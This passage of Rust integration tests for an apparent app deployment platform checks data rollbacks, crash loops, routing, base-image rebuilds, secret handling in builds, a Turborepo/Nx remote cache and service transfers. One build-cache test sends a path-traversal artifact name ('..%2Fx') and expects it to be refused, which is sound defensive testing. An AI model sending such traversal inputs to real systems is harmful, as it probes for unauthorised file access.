/// drives it on from its last kept step: that rewind asked again under the backup name it kept,
/// one image rollback.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_rollback_with_its_data_rewinds_each_database_as_the_caller() {
    let mut w = world().await;
    let (svc, d1) = image_service(&w, "rewinds", json!({"port": 80})).await;
    let id = svc["id"].as_str().unwrap().to_string();
    let base = format!("/v1/apps/services/{id}/environments/production");
    for l in ["postgres/main", "redis/cache"] {
        assert_eq!(call(&w.api, "PUT", &format!("/v1/apps/services/{id}/links/{l}"), Some(json!({}))).await.0, StatusCode::OK);
    }
    let (_, d2) = call(&w.api, "POST", &format!("{base}/deploys"), Some(json!({}))).await;
    let d2 = settled(&w, &id, "production", d2["id"].as_str().unwrap()).await;
    assert_eq!(d2["status"], "active", "{d2}");
    let points = d2["restore_points"].as_array().unwrap();
    assert_eq!(points.iter().map(|p| p["kind"].as_str().unwrap()).collect::<Vec<_>>(), ["postgres", "redis"], "{d2}");
    assert!(points[0]["lsn"].is_string() && points[0]["branch"] == "br_main", "{d2}");
    let as_person = |user: &'static str, path: String, body: Value| {
        let api = w.api.clone();
        async move {
            let mut req = Request::builder().method("POST").uri(path).header("content-type", "application/json").body(Body::from(body.to_string())).unwrap();
            req.extensions_mut().insert(roll_auth::SignedIn { user: user.into(), handle: user.into(), admin: false, code_owner: None, session: "ses_1".into() });
            let resp = api.oneshot(req).await.unwrap();
            let st = resp.status();
            (st, serde_json::from_slice::<Value>(&resp.into_body().collect().await.unwrap().to_bytes()).unwrap_or(Value::Null))
        }
    };
    // The dry run says what goes back where, and that bob may not rewind the Redis.
    let (st, plan) = as_person("usr_bob", format!("{base}/rollback"), json!({"data": true, "dry_run": true})).await;
    assert_eq!((st, &plan["to"], &plan["points_of"], &plan["ready"]), (StatusCode::OK, &d1["id"], &d2["id"], &json!(false)), "{plan}");
    assert_eq!(plan["databases"].as_array().unwrap().iter().map(|d| d["allowed"].as_bool().unwrap()).collect::<Vec<_>>(), [true, false], "{plan}");
    // Refused before anything changes, naming what he lacks.
    let (st, e) = as_person("usr_bob", format!("{base}/rollback"), json!({"data": true})).await;
    assert_eq!(st, StatusCode::FORBIDDEN, "{e}");
    assert!(e["error"].as_str().unwrap().contains("redis:cache") && !e["error"].as_str().unwrap().contains("postgres:main"), "{e}");
    assert!(REWOUND.lock().is_empty());
    assert_eq!(call(&w.api, "GET", &format!("{base}/data-rollback"), None).await.0, StatusCode::NOT_FOUND);
    let env = w.apps.store.environment(&id, "production").unwrap();
    assert_eq!((env.maintenance, env.active.as_deref()), (None, d2["id"].as_str()));
    // A database another service uses too is refused, naming it: rewinding it would rewind theirs.
    let (other, _) = image_service(&w, "neighbour", json!({"port": 80})).await;
    let other = other["id"].as_str().unwrap().to_string();
    assert_eq!(call(&w.api, "PUT", &format!("/v1/apps/services/{other}/links/postgres/main"), Some(json!({}))).await.0, StatusCode::OK);
    let (st, e) = as_person("usr_ada", format!("{base}/rollback"), json!({"data": true})).await;
    assert!(st == StatusCode::CONFLICT && e["error"].as_str().unwrap().contains("neighbour/production uses it too"), "{st} {e}");
    assert_eq!(call(&w.api, "DELETE", &format!("/v1/apps/services/{other}/links/postgres/main"), None).await.0, StatusCode::NO_CONTENT);
    // Ada may: each database rewound as her, then the image, then out of maintenance.
    REWIND_HOLD.store(true, Ordering::SeqCst);
    let (st, r) = as_person("usr_ada", format!("{base}/deploys/{}/rollback", d1["id"].as_str().unwrap()), json!({"data": true})).await;
    assert_eq!((st, &r["state"]), (StatusCode::ACCEPTED, &json!("maintenance")), "{r}");
    // While a database is rewound nothing of the environment's writes: in maintenance, paused,
    // its schedules off; no deploy of any kind, and no resume.
    for _ in 0..1000 {
        if REWINDING.load(Ordering::SeqCst) {
            break;
        }
        tokio::time::sleep(Duration::from_millis(10)).await;
    }
    let env = w.apps.store.environment(&id, "production").unwrap();
    assert!(env.maintenance.is_some() && env.paused && !w.apps.store.scheduled(&id, "production").unwrap(), "stopped while rewinding");
    for (method, path, body) in [("POST", format!("{base}/deploys"), json!({})), ("POST", format!("{base}/redeploy"), json!({})), ("PUT", base.clone(), json!({"paused": false})), ("PUT", base.clone(), json!({"scheduled": true}))] {
        let (st, e) = call(&w.api, method, &path, Some(body.clone())).await;
        assert!(st == StatusCode::CONFLICT && e["error"].as_str().unwrap().contains("rollback with its data"), "{method} {path} {body}: {st} {e}");
    }
    // rolld dies in the first rewind, its backup's name kept, the database still pending; a new
    // process on the same store takes it from there.
    REWIND_DIES.store(true, Ordering::SeqCst);
    for _ in 0..1000 {
        if REWIND_DIED.load(Ordering::SeqCst) {
            break;
        }
        tokio::time::sleep(Duration::from_millis(10)).await;
    }
    assert!(REWIND_DIED.load(Ordering::SeqCst));
    let (left, _) = w.apps.store.data_rollback(r["id"].as_str().unwrap()).unwrap().unwrap();
    assert_eq!((left.databases[0].state.as_str(), left.databases[0].backup.clone()), ("pending", Some(format!("before-{}", r["id"].as_str().unwrap()))));
    REWIND_DIES.store(false, Ordering::SeqCst);
    REWIND_HOLD.store(false, Ordering::SeqCst);
    w.restart().await;
    let mut done = Value::Null;
    for _ in 0..1000 {
        done = call(&w.api, "GET", &format!("{base}/data-rollback"), None).await.1;
        if done["state"] == "done" || done["state"] == "failed" {
            break;
        }
        tokio::time::sleep(Duration::from_millis(10)).await;
    }
    assert_eq!(done["state"], "done", "{done}");
    let rewound = REWOUND.lock().clone();
    assert_eq!(rewound, [format!("postgres:main/br_main {} as usr_ada", points[0]["lsn"].as_str().unwrap()), format!("redis:cache {} as usr_ada", points[1]["at"])]);
    // Each backup named before its product was asked, so a retry would keep that one.
    let named = format!("before-{}", done["id"].as_str().unwrap());
    assert!(done["databases"].as_array().unwrap().iter().all(|d| d["state"] == "rewound" && d["backup"] == named.as_str() && d["kept"].as_str().unwrap().ends_with(&named)), "{done}");
    let env = w.apps.store.environment(&id, "production").unwrap();
    let live = w.apps.store.deployment(env.active.as_deref().unwrap()).unwrap();
    assert_eq!((env.maintenance, live.rollback_of.as_deref(), Some(live.id.as_str())), (None, d1["id"].as_str(), done["deployment"].as_str()));
    assert!(!env.paused && w.apps.store.scheduled(&id, "production").unwrap(), "what it stopped runs again");
    let rollbacks = w.apps.store.deployments(&id, "production", 100, None).unwrap().into_iter().filter(|x| x.rollback_of.as_deref() == d1["id"].as_str()).count();
    assert_eq!(rollbacks, 1, "one image rollback");
    let (_, act) = call(&w.api, "GET", &format!("/v1/apps/services/{id}/activity"), None).await;
    let steps: Vec<&str> = act.as_array().unwrap().iter().rev().filter_map(|e| e["kind"].as_str()).filter(|k| k.starts_with("audit.data_rollback.")).collect();
    assert_eq!(steps, ["audit.data_rollback.started", "audit.data_rollback.maintenance", "audit.data_rollback.rewound", "audit.data_rollback.rewound", "audit.data_rollback.deploying", "audit.data_rollback.done"], "{act}");
}

/// A worker that keeps crashing is restarted each time (backing off), and three crashes in ten
/// minutes are a crash loop: on the environment with why, and one event, sent to the project's
/// targets.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_crashing_worker_restarts_and_its_crash_loop_is_one_event() {
    let w = world_with(|c| c.live.restart_backoff = Duration::from_millis(5)).await;
    let got: Arc<Mutex<Vec<Value>>> = Default::default();
    let g = got.clone();
    let hook = axum::Router::new().route("/hook", axum::routing::post(move |b: bytes::Bytes| {
        let g = g.clone();
        async move {
            g.lock().push(serde_json::from_slice(&b).unwrap());
            StatusCode::OK
        }
    }));
    let l = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let at = l.local_addr().unwrap();
    tokio::spawn(axum::serve(l, hook).into_future());
    call(&w.api, "POST", &format!("/v1/apps/projects/{}/notifications", w.project), Some(json!({"url": format!("http://{at}/hook")}))).await;
    let (svc, d) = image_service(&w, "billing", json!({"type": "worker", "min_instances": 1, "memory_mb": 256})).await;
    assert_eq!(d["status"], "active", "{d}");
    let id = svc["id"].as_str().unwrap().to_string();
    let live = w.apps.live(&id, "production");
    fn running(w: &World, id: &str) -> Vec<String> {
        w.fake.instances(id).into_iter().filter(|(_, _, st)| *st == FakeState::Running).map(|(n, _, _)| n).collect()
    }
    async fn ticks(live: &Arc<apps_control::live::EnvLive>, w: &World, id: &str, done: impl Fn() -> bool) -> bool {
        for _ in 0..200 {
            live.tick().await;
            if running(w, id).len() == 1 && done() {
                return true;
            }
            tokio::time::sleep(Duration::from_millis(10)).await;
        }
        false
    }
    for n in 0..3 {
        let up = running(&w, &id);
        assert_eq!(up.len(), 1, "one running worker: {:?}", w.fake.instances(&id));
        w.fake.crash(&up[0]);
        assert!(ticks(&live, &w, &id, || true).await, "crash {n}: restarted");
    }
    let (_, env) = call(&w.api, "GET", &format!("/v1/apps/services/{id}/environments/production"), None).await;
    assert_eq!(env["crash_loop"]["crashes"], 3, "{env}");
    assert!(env["crash_loop"]["last_error"].as_str().unwrap().contains("137"), "{env}");
    // Each crash is an event of its own too, with its reason (not only the loop).
    let mut crashed = Vec::new();
    for _ in 0..500 {
        crashed = call(&w.api, "GET", "/v1/apps/events?after=0", None).await.1["events"].as_array().unwrap().iter().filter(|e| e["kind"] == "instance.crashed").cloned().collect();
        if crashed.len() >= 3 {
            break;
        }
        tokio::time::sleep(Duration::from_millis(10)).await;
    }
    assert!(crashed.len() >= 3 && crashed[0]["data"]["reason"].as_str().unwrap_or("").contains("137"), "{crashed:?}");
    let mut sent = Vec::new();
    for _ in 0..500 {
        sent = got.lock().iter().filter(|b| b["type"] == "crash_loop").cloned().collect();
        if !sent.is_empty() {
            break;
        }
        tokio::time::sleep(Duration::from_millis(10)).await;
    }
    assert_eq!(sent.len(), 1, "{sent:?}");
    assert_eq!(sent[0]["service"].as_str(), Some(id.as_str()));
    let events = call(&w.api, "GET", "/v1/apps/events?after=0", None).await.1;
    assert_eq!(events["events"].as_array().unwrap().iter().filter(|e| e["kind"] == "crash_loop").count(), 1, "once, however long it lasts: {events}");
    // Killed by the kernel for its memory: the log says so, with its limit.
    w.fake.oom(&running(&w, &id)[0]);
    let logs = format!("/v1/apps/services/{id}/environments/production/logs");
    let oom = || async { call(&w.api, "GET", &logs, None).await.1.to_string() };
    for _ in 0..200 {
        if oom().await.contains("ran out of memory") {
            break;
        }
        live.tick().await;
        tokio::time::sleep(Duration::from_millis(10)).await;
    }
    let log = oom().await;
    assert!(log.contains("ran out of memory") && log.contains("its limit is 256 MB"), "{log}");
    // A worker with a `health_command` whose check fails (a consumer that hung, its process up)
    // is replaced as a crash and says why; its check goes to the runtime with the interval and
    // failures it was given, and a web service can't have one.
    let (st, bad) = call(&w.api, "POST", "/v1/apps/services", Some(json!({ "project": w.project, "name": "webcheck", "source": {"kind": "image", "image": "nginx:1.27"}, "run": {"port": 80, "health_command": "true"} }))).await;
    assert_eq!(st, StatusCode::BAD_REQUEST, "{bad}");
    let (svc, _) = image_service(&w, "consumer", json!({"type": "worker", "min_instances": 1, "health_command": "test -f /tmp/alive", "health_every_s": 5, "health_failures": 2})).await;
    let cid = svc["id"].as_str().unwrap().to_string();
    let clive = w.apps.live(&cid, "production");
    let first = running(&w, &cid);
    assert_eq!(first.len(), 1, "{:?}", w.fake.instances(&cid));
    let h = w.fake.spec(&first[0]).unwrap().health.unwrap();
    assert_eq!((h.command.as_str(), h.every, h.failures), ("test -f /tmp/alive", Duration::from_secs(5), 2));
    let starts = w.fake.counts.starts.load(Ordering::SeqCst);
    w.fake.fail_health(&first[0]);
    assert!(ticks(&clive, &w, &cid, || w.fake.counts.starts.load(Ordering::SeqCst) > starts).await, "started again: {:?}", w.fake.instances(&cid));
    let log = call(&w.api, "GET", &format!("/v1/apps/services/{cid}/environments/production/logs"), None).await.1.to_string();
    assert!(log.contains("its health command failed 2 times in a row"), "{log}");
    // A restart policy: `on_failure` leaves a worker that ends cleanly stopped, nothing taking its
    // place, until a restart.
    let (st, e) = call(&w.api, "POST", "/v1/apps/services", Some(json!({ "project": w.project, "name": "site", "source": {"kind": "image", "image": "nginx:1.27"}, "run": {"port": 80, "restart": "never"} }))).await;
    assert_eq!(st, StatusCode::BAD_REQUEST, "workers only: {e}");
    let (svc, _) = image_service(&w, "jobs", json!({"type": "worker", "restart": "on_failure", "restart_tries": 3})).await;
    let jid = svc["id"].as_str().unwrap().to_string();
    let jlive = w.apps.live(&jid, "production");
    assert!(ticks(&jlive, &w, &jid, || true).await, "{:?}", w.fake.instances(&jid));
    w.fake.exit(&running(&w, &jid)[0], 0);
    jlive.tick().await;
    tokio::time::sleep(Duration::from_millis(10)).await;
    jlive.tick().await;
    assert!(running(&w, &jid).is_empty(), "{:?}", w.fake.instances(&jid));
    assert_eq!(w.fake.instances(&jid).len(), 1, "no new instance");
    assert_eq!(call(&w.api, "POST", &format!("/v1/apps/services/{jid}/environments/production/restart"), None).await.0, StatusCode::ACCEPTED);
    assert!(ticks(&jlive, &w, &jid, || true).await, "running after a restart");
}

/// An environment's route sends a path to another service of the project (its environment of
/// the same name, the path as it came); other paths stay its own, and a route must name a
/// service the project has.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_route_sends_a_path_to_another_service() {
    let w = world().await;
    let (web, _) = image_service(&w, "web", json!({"port": 80})).await;
    let (api, _) = image_service(&w, "api", json!({"port": 80})).await;
    let base = format!("/v1/apps/services/{}/environments/production", web["id"].as_str().unwrap());
    let (st, e) = call(&w.api, "PUT", &base, Some(json!({"routes": [{"path": "/api/*", "service": "api"}]}))).await;
    assert_eq!(st, StatusCode::OK, "{e}");
    assert_eq!(e["routes"], json!([{"path": "/api/*", "service": "api"}]));
    let h = host(&web["environments"][0]["url"]);
    let (st, b) = visit(&w, &h, "/api/users?x=1").await;
    let api_dep = call(&w.api, "GET", &format!("/v1/apps/services/{}/environments/production", api["id"].as_str().unwrap()), None).await.1["active"]["id"].clone();
    assert_eq!((st, &b["deployment"], b["path"].as_str()), (StatusCode::OK, &api_dep, Some("/api/users")), "{b}");
    let (_, b) = visit(&w, &h, "/about").await;
    assert_ne!(b["deployment"], api_dep, "its own paths stay its own: {b}");
    for bad in [json!([{"path": "/x/*", "service": "nope"}]), json!([{"path": "/x/*", "service": "web"}]), json!([{"path": "/a*b", "service": "api"}])] {
        assert_eq!(call(&w.api, "PUT", &base, Some(json!({ "routes": bad }))).await.0, StatusCode::BAD_REQUEST, "{bad}");
    }
}

/// A built service keeps the digests of the images it builds on; one that moves in its registry
/// is said once (the environment's `base_updated`, `deploy.base_updated`), and with
/// `rebuild_on_base` the same revision is built again without the cache.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_moved_base_image_is_said_and_built_again() {
    let w = world().await;
    let (st, svc) = call(&w.api, "POST", "/v1/apps/services", Some(json!({ "project": w.project, "name": "site", "source": {"kind": "repo", "repo": "acme/site"} }))).await;
    assert_eq!(st, StatusCode::CREATED, "{svc}");
    let id = svc["id"].as_str().unwrap().to_string();
    let d1 = settled(&w, &id, "production", svc["environments"][0]["latest"]["id"].as_str().unwrap()).await;
    let base = d1["plan"]["bases"][0]["image"].as_str().unwrap_or_else(|| panic!("{d1}")).to_string();
    let env = format!("/v1/apps/services/{id}/environments/production");
    assert!(w.apps.watch_bases().await.is_empty());
    assert!(call(&w.api, "GET", &env, None).await.1.get("base_updated").is_none(), "nothing moved yet");
    w.fake.move_tag(&base, &format!("sha256:{}", "1".repeat(64)));
    assert!(w.apps.watch_bases().await.is_empty(), "said, not built: rebuild_on_base is off");
    w.apps.watch_bases().await;
    assert_eq!(call(&w.api, "GET", &env, None).await.1["base_updated"], json!([base]));
    let events = call(&w.api, "GET", "/v1/apps/events?after=0", None).await.1;
    assert_eq!(events["events"].as_array().unwrap().iter().filter(|e| e["kind"] == "deploy.base_updated").count(), 1, "once per new digest: {events}");
    let (st, _) = call(&w.api, "PATCH", &format!("/v1/apps/services/{id}"), Some(json!({"run": {"rebuild_on_base": true}}))).await;
    assert!(st.is_success());
    w.fake.move_tag(&base, &format!("sha256:{}", "2".repeat(64)));
    let started = w.apps.watch_bases().await;
    assert_eq!(started.len(), 1, "built again");
    let d = settled(&w, &id, "production", &started[0]).await;
    assert_eq!((d["revision"].clone(), d["status"].as_str()), (d1["revision"].clone(), Some("active")), "the same revision: {d}");
    assert!(w.fake.built.lock().last().unwrap().0, "without the cache");
    // An image environment that follows its tag deploys when the tag moves, once, and not while
    // it stays put; a rollback while following isn't undone.
    let (svc, i1) = image_service(&w, "api", json!({"port": 80})).await;
    let iid = svc["id"].as_str().unwrap().to_string();
    let ienv = format!("/v1/apps/services/{iid}/environments/production");
    let (st, e) = call(&w.api, "PUT", &ienv, Some(json!({"follow_tag": true}))).await;
    assert_eq!((st, e["follow_tag"].clone()), (StatusCode::OK, json!(true)), "{e}");
    assert!(w.apps.watch_tags().await.is_empty(), "the tag still points at what runs");
    let moved = format!("sha256:{}", "3".repeat(64));
    w.fake.move_tag("nginx:1.27", &moved);
    let started = w.apps.watch_tags().await;
    assert_eq!(started.len(), 1, "one deploy for the move");
    let i2 = settled(&w, &iid, "production", &started[0]).await;
    assert_eq!((i2["status"].as_str(), i2["actor"].as_str()), (Some("active"), Some("tag watch")), "{i2}");
    assert!(i2["image"].as_str().unwrap().ends_with(&moved), "{i2}");
    assert!(w.apps.watch_tags().await.is_empty(), "deployed: nothing more to do");
    let (_, r) = call(&w.api, "POST", &format!("{ienv}/deploys/{}/rollback", i1["id"].as_str().unwrap()), None).await;
    assert_eq!(settled(&w, &iid, "production", r["id"].as_str().unwrap()).await["status"], "active");
    assert!(w.apps.watch_tags().await.is_empty(), "the rollback stays");
}

/// A closed environment builds on its project's closed build network (out only through roll's
/// proxy, to public hosts) and gets none of its secret values, only the rest; its instances still
/// get them all. An open one builds on the node's build network (the same proxy, every value).
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_closed_environments_build_gets_no_secret_values() {
    let w = world().await;
    let (st, svc) = call(&w.api, "POST", "/v1/apps/services", Some(json!({ "project": w.project, "name": "site", "source": {"kind": "repo", "repo": "acme/site"} }))).await;
    assert_eq!(st, StatusCode::CREATED, "{svc}");
    let id = svc["id"].as_str().unwrap().to_string();
    settled(&w, &id, "production", svc["environments"][0]["latest"]["id"].as_str().unwrap()).await;
    let env = format!("/v1/apps/services/{id}/environments/production");
    // A runtime-only variable (Vercel's and Netlify's scopes) reaches the instances but never a
    // build's steps; one that isn't the environment's own is refused.
    let (st, b) = call(&w.api, "PATCH", &format!("{env}/variables"), Some(json!({"set": {"API_TOKEN": "tok_9f8e7d6c5b", "DATABASE_URL": "postgres://app:tok_9f8e7d6c5b@db/app", "GREETING": "hello-world", "SESSION_KEY": "plain"}, "seal": ["API_TOKEN"], "runtime_only": {"SESSION_KEY": true}}))).await;
    assert!(st.is_success(), "{b}");
    assert!(b["vars"].as_array().unwrap().iter().any(|x| x["name"] == "SESSION_KEY" && x["runtime_only"] == true), "{b}");
    assert_eq!(call(&w.api, "PATCH", &format!("{env}/variables"), Some(json!({"runtime_only": {"NOPE": true}}))).await.0, StatusCode::BAD_REQUEST);
    // A bigger build machine (`build.size`): the builder is asked for its CPUs and memory.
    assert_eq!(call(&w.api, "PATCH", &format!("/v1/apps/services/{id}"), Some(json!({"build": {"size": "huge"}}))).await.0, StatusCode::BAD_REQUEST);
    assert_eq!(call(&w.api, "PATCH", &format!("/v1/apps/services/{id}"), Some(json!({"build": {"size": "large"}}))).await.0, StatusCode::OK);
    // A deploy that asks to be built closed (roll previews' for a fork's head) is refused while
    // the environment is open; a node without the field refuses it as unknown.
    assert_eq!(call(&w.api, "POST", &format!("{env}/deploys"), Some(json!({"closed": true}))).await.0, StatusCode::CONFLICT);
    let (st, e) = call(&w.api, "PUT", &env, Some(json!({"egress": {"mode": "roll"}}))).await;
    assert_eq!((st, e["build_closed"].as_bool()), (StatusCode::OK, Some(true)), "{e}");
    let (st, d) = call(&w.api, "POST", &format!("{env}/deploys"), Some(json!({"closed": true}))).await;
    assert_eq!(st, StatusCode::ACCEPTED, "{d}");
    let dep = d["id"].as_str().unwrap().to_string();
    settled(&w, &id, "production", &dep).await;
    let vars = w.fake.build_vars.lock().last().cloned().unwrap();
    assert!(vars.contains(&"GREETING".to_string()) && !vars.contains(&"API_TOKEN".to_string()) && !vars.contains(&"DATABASE_URL".to_string()) && !vars.contains(&"SESSION_KEY".to_string()), "{vars:?}");
    assert_eq!(w.fake.build_sizes.lock().last().copied(), Some((8.0, 16384)));
    // Active a moment before its template is the live one on a loaded machine: waited for.
    let live = w.apps.live(&id, "production");
    for _ in 0..200 {
        if live.template().is_some_and(|t| t.deployment == dep) {
            break;
        }
        tokio::time::sleep(Duration::from_millis(10)).await;
    }
    assert!(live.template().unwrap().spec.vars.iter().any(|(k, _)| k == "SESSION_KEY"), "its instances still get it");
    let nets = w.fake.build_networks.lock().clone();
    assert_eq!((nets.first(), nets.last()), (Some(&Some("roll-apps-build".to_string())), Some(&Some(format!("roll-apps-build-{}", w.project.strip_prefix("prj_").unwrap_or(&w.project))))), "{nets:?}");
    // Open again and no longer runtime-only: the next build has it.
    assert_eq!(call(&w.api, "PUT", &env, Some(json!({"egress": null}))).await.0, StatusCode::OK);
    assert_eq!(call(&w.api, "PATCH", &format!("{env}/variables"), Some(json!({"runtime_only": {"SESSION_KEY": false}}))).await.0, StatusCode::OK);
    let (_, d) = call(&w.api, "POST", &format!("{env}/deploys"), Some(json!({"no_cache": true}))).await;
    settled(&w, &id, "production", d["id"].as_str().unwrap()).await;
    let vars = w.fake.build_vars.lock().last().cloned().unwrap();
    assert!(vars.contains(&"SESSION_KEY".to_string()), "{vars:?}");
}

/// A remote build cache for Turborepo and Nx (Vercel's Remote Cache): a build gets its
/// environment's cache for its source (never a closed build, nor one without the cache),
/// Turborepo's `/v8/artifacts` and Nx's `/v1/cache` write and read it back with its token,
/// another environment's or source's token reads none of it, and a leaked token stops at once
/// and empties what it could write.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn builds_share_a_remote_cache_for_turborepo_and_nx() {
    let w = world_full(|_| {}, true, |_| {}).await;
    let (st, svc) = call(&w.api, "POST", "/v1/apps/services", Some(json!({ "project": w.project, "name": "site", "source": {"kind": "repo", "repo": "acme/site"} }))).await;
    assert_eq!(st, StatusCode::CREATED, "{svc}");
    let id = svc["id"].as_str().unwrap().to_string();
    settled(&w, &id, "production", svc["environments"][0]["latest"]["id"].as_str().unwrap()).await;
    let vars = w.fake.build_vars.lock().last().cloned().unwrap();
    for k in ["TURBO_API", "TURBO_TOKEN", "TURBO_TEAM", "NX_SELF_HOSTED_REMOTE_CACHE_SERVER", "NX_SELF_HOSTED_REMOTE_CACHE_ACCESS_TOKEN"] {
        assert!(vars.contains(&k.to_string()), "{k}: {vars:?}");
    }
    let scope = |src: &str, env: &str| apps_control::build_cache::scope(&apps_control::model::Source::Repo { repo: src.into(), root: None }, &id, env);
    let token = w.apps.store.build_cache_token(&w.project, &scope("acme/site", "production")).unwrap();
    assert!(token.starts_with("rlr_") && roll_auth::credentials::checksum_ok(&token));
    let send = |method: &str, path: &str, token: &str, body: &'static str, headers: Vec<(&'static str, &'static str)>| {
        let mut b = Request::builder().method(method).uri(format!("/_roll/cache{path}")).header("authorization", format!("Bearer {token}"));
        for (k, v) in headers {
            b = b.header(k, v);
        }
        let (public, req) = (w.public.clone(), b.body(Body::from(body)).unwrap());
        async move {
            let r = public.oneshot(req).await.unwrap();
            let (st, h) = (r.status(), r.headers().clone());
            (st, h, String::from_utf8(r.into_body().collect().await.unwrap().to_bytes().to_vec()).unwrap())
        }
    };
    assert!(send("GET", "/v8/artifacts/status", &token, "", vec![]).await.2.contains("enabled"));
    // Turborepo: written with its duration and signature, read back with them.
    let (st, _, _) = send("PUT", "/v8/artifacts/a1b2c3", &token, "turbo-tarball", vec![("x-artifact-duration", "1200"), ("x-artifact-tag", "sig-1")]).await;
    assert_eq!(st, StatusCode::ACCEPTED);
    let (st, h, body) = send("GET", "/v8/artifacts/a1b2c3", &token, "", vec![]).await;
    assert_eq!((st, body.as_str(), h["x-artifact-duration"].to_str().unwrap(), h["x-artifact-tag"].to_str().unwrap()), (StatusCode::OK, "turbo-tarball", "1200", "sig-1"));
    assert_eq!(send("HEAD", "/v8/artifacts/ffff", &token, "", vec![]).await.0, StatusCode::NOT_FOUND);
    assert_eq!(send("GET", "/v8/artifacts/..%2Fx", &token, "", vec![]).await.0, StatusCode::BAD_REQUEST);
    // Nx: never overwritten.
    assert_eq!(send("PUT", "/v1/cache/a1b2c3", &token, "again", vec![]).await.0, StatusCode::CONFLICT);
    assert_eq!(send("PUT", "/v1/cache/d4e5f6", &token, "nx-tarball", vec![]).await.0, StatusCode::OK);
    assert_eq!(send("GET", "/v1/cache/d4e5f6", &token, "", vec![]).await.2, "nx-tarball");
    // What it holds is metered to the service that builds from it, hourly.
    w.apps.cron_pass(code_sql::now_ms() + 3_600_000).await;
    let stored: f64 = w.apps.store.usage(&id, Some("production"), 0).unwrap().iter().map(|(_, u)| u.stored_gb_hours).sum();
    assert!(stored > 0.0, "{stored}");
    // Another environment's cache is its own, and another source's; a wrong token reads nothing.
    for other in [scope("acme/site", "staging"), scope("someone/else", "production")] {
        let t = w.apps.store.build_cache_token(&w.project, &other).unwrap();
        assert_eq!(send("GET", "/v8/artifacts/a1b2c3", &t, "", vec![]).await.0, StatusCode::NOT_FOUND);
    }
    assert_eq!(send("GET", "/v8/artifacts/a1b2c3", "rlr_nope", "", vec![]).await.0, StatusCode::UNAUTHORIZED);
    // Leaked: stops at once, and the next build gets a new one.
    assert!(w.apps.revoke_leaked_address(&token).is_some());
    assert_eq!(send("GET", "/v8/artifacts/a1b2c3", &token, "", vec![]).await.0, StatusCode::UNAUTHORIZED);
    let fresh = w.apps.store.build_cache_token(&w.project, &scope("acme/site", "production")).unwrap();
    assert_ne!(fresh, token);
    assert_eq!(send("GET", "/v8/artifacts/a1b2c3", &fresh, "", vec![]).await.0, StatusCode::NOT_FOUND, "emptied");
    // A deploy without the cache gets none.
    let (_, d) = call(&w.api, "POST", &format!("/v1/apps/services/{id}/environments/production/deploys"), Some(json!({"no_cache": true}))).await;
    settled(&w, &id, "production", d["id"].as_str().unwrap()).await;
    assert!(!w.fake.build_vars.lock().last().unwrap().iter().any(|k| k.starts_with("TURBO_")));
    // A closed build gets no cache (a fork's code would fill what trusted builds read).
    let env = format!("/v1/apps/services/{id}/environments/production");
    call(&w.api, "PUT", &env, Some(json!({"egress": {"mode": "roll"}}))).await;
    let (_, d) = call(&w.api, "POST", &format!("{env}/deploys"), Some(json!({"closed": true}))).await;
    settled(&w, &id, "production", d["id"].as_str().unwrap()).await;
    assert!(!w.fake.build_vars.lock().last().unwrap().iter().any(|k| k.starts_with("TURBO_")));
}

/// Moving a service to another project (Render's, Vercel's transfers): refused while it's tied to
/// the old one, naming what ties it; then it's the new project's (its card too), what it used
/// stays the old project's, and its live environment redeploys there.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_service_moves_to_another_project() {
    let w = world_full(|_| {}, false, |d| d.secrets = Arc::new(BindsRefs)).await;
    let other = w.ws.create("", "beta", "", None).unwrap().id;
    let (svc, _) = image_service(&w, "api", json!({"port": 80, "min_instances": 1})).await;
    let id = svc["id"].as_str().unwrap().to_string();
    let hour = code_sql::now_ms() / 3_600_000;
    w.apps.store.add_usage(&id, "production", hour, &apps_control::store::UsageAdd { cpu_seconds: 1000.0, ..Default::default() }).unwrap();
    let mv = format!("/v1/apps/services/{id}/move");
    assert_eq!(call(&w.api, "POST", &mv, Some(json!({"project": "prj_nope"}))).await.0, StatusCode::NOT_FOUND);
    // A roll:// reference names this project's secrets: it holds it here.
    let env = format!("/v1/apps/services/{id}/environments/production");
    call(&w.api, "PATCH", &format!("{env}/variables"), Some(json!({"set": {"API_KEY": "roll://production/stripe"}}))).await;
    let (st, e) = call(&w.api, "POST", &mv, Some(json!({"project": other}))).await;
    assert!(st == StatusCode::CONFLICT && e.to_string().contains("API_KEY"), "{st} {e}");
    call(&w.api, "PATCH", &format!("{env}/variables"), Some(json!({"unset": ["API_KEY"]}))).await;
    // A token with admin on this service alone can't take it into another project.
    let scope: roll_auth::scope::Scope = serde_json::from_value(json!([{"product": "apps", "resources": [{"id": id}], "actions": {"admin": "allow"}}])).unwrap();
    let grant = roll_auth::Grant { id: "tok_m".into(), name: "ci".into(), kind: roll_auth::GrantKind::Token, scope: Arc::new(scope), user: None, ask_otherwise: false, consented: false };
    let mut req = Request::builder().method("POST").uri(&mv).header("content-type", "application/json").body(Body::from(json!({"project": other}).to_string())).unwrap();
    req.extensions_mut().insert(grant);
    req.extensions_mut().insert(roll_auth::Operator);
    assert_eq!(w.api.clone().oneshot(req).await.unwrap().status(), StatusCode::FORBIDDEN);
    let (st, moved) = call(&w.api, "POST", &mv, Some(json!({"project": other}))).await;
    assert_eq!((st, moved["project"].as_str()), (StatusCode::OK, Some(other.as_str())), "{moved}");
    assert_eq!(moved["redeployed"][0]["environment"], "production", "{moved}");
    assert_eq!(*w.fake.builders_removed.lock(), std::slice::from_ref(&w.project), "the project it left has no service: its builders go");
    // Its redeploy holds nothing: the next push still goes live.
    let e = call(&w.api, "GET", &env, None).await.1;
    assert!(e["held"] != true, "{e}");
    assert_eq!(call(&w.api, "GET", &format!("/v1/apps/services/{id}"), None).await.1["project"], other.as_str());
    let card = w.ws.get(roll_workspace::Scope::All, &other).unwrap().resources.into_iter().any(|r| r.kind == roll_workspace::Kind::Service && r.r#ref == id);
    assert!(card, "its card moved");
    // What it used is still the old project's month.
    let (_, used) = call(&w.api, "GET", &format!("/v1/apps/projects/{}/usage", w.project), None).await;
    assert!(used["total_usd"].as_f64().is_some_and(|u| u > 0.0), "{used}");
    // A second service of that name there is a conflict.
